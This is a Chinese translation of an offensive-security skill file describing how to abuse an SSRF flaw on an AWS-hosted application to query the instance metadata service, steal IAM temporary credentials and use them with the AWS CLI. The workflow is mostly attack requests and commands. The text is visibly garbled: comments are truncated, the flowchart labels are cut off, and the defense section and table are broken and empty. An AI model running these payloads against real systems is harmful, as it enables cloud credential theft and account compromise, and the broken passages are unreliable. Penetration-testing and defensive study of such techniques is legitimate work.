---
name: ssrf-aws-metadata-abuse
title: SSRF 到 AWS 元数据滥用
description: 利用托管在 AWS 上的应用程序中的服务端请求伪造（SSRF）漏洞，访问高度敏感的实例元数据服务（IMDS）。这使攻击者能够窃取有效的 IAM 角色与临时安全凭据，导致灾难性的云账户沦陷。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [ssrf, aws, imds, cloud-security, penetration-testing, iam]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/ssrf-aws-metadata-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# SSRF 到 AWS 元数据滥用

## 使用场景
- 当你在怀疑或已知托管于 Amazon Web Services（AWS）的应用程序中发现了 SSRF 漏洞（基于用户输入抓取外部 URL 的功能）时。
- 通过 IAM 凭据窃取，将 Web 漏洞升级为整个云环境的沦陷，以展示 SSRF 的严重影响。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别 SSRF

```text
# 概念：应用程序接收一个 URL ```

### 阶段 2：查询 AWS IMDS（实例元数据服务）

```http
# 概念：AWS 实例 1. IMDSv1（较旧的、易于利用的 POST /api/fetch-image HTTP/1.1
Host: target.com
{"url": "http://169.254.169.254/latest/meta-data/"}

# 目标 POST /api/fetch-image HTTP/1.1
{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}

# 响应 HTTP/1.1 200 OK
ec2-role-name
```

### 阶段 3：窃取 IAM 凭据

```http
# 1. 获取 POST /api/fetch-image HTTP/1.1
{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role-name"}

# 响应 {
  "Code" : "Success",
  "LastUpdated" : "2023-10-27T01:02:03Z",
  "Type" : "AWS-HMAC",
  "AccessKeyId" : "ASIA...",
  "SecretAccessKey" : "...",
  "Token" : "IQoJb3JpZ2lu...",
  "Expiration" : "2023-10-27T07:15:30Z"
}
```

### 阶段 4：滥用凭据

```bash
# export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="IQoJb3JpZ2lu..."

# aws sts get-caller-identity
aws s3 ls
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Discover SSRF ] --> B{Try IMDS ]}
    B -->|Success| C[Extract ]
    B -->|Timeout/Block| D[Attempt ]
    C --> E[Exploit ]
```

## 🔵 蓝队检测与防御
- **强制启用 IMDSv2**：**网络分段/防火墙**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
SSRF AWS 元数据滥用 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- AWS 文档：[Instance metadata and user data](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html)
- PortSwigger：[SSRF](https://portswigger.net/web-security/ssrf)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/ssrf-aws-metadata-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
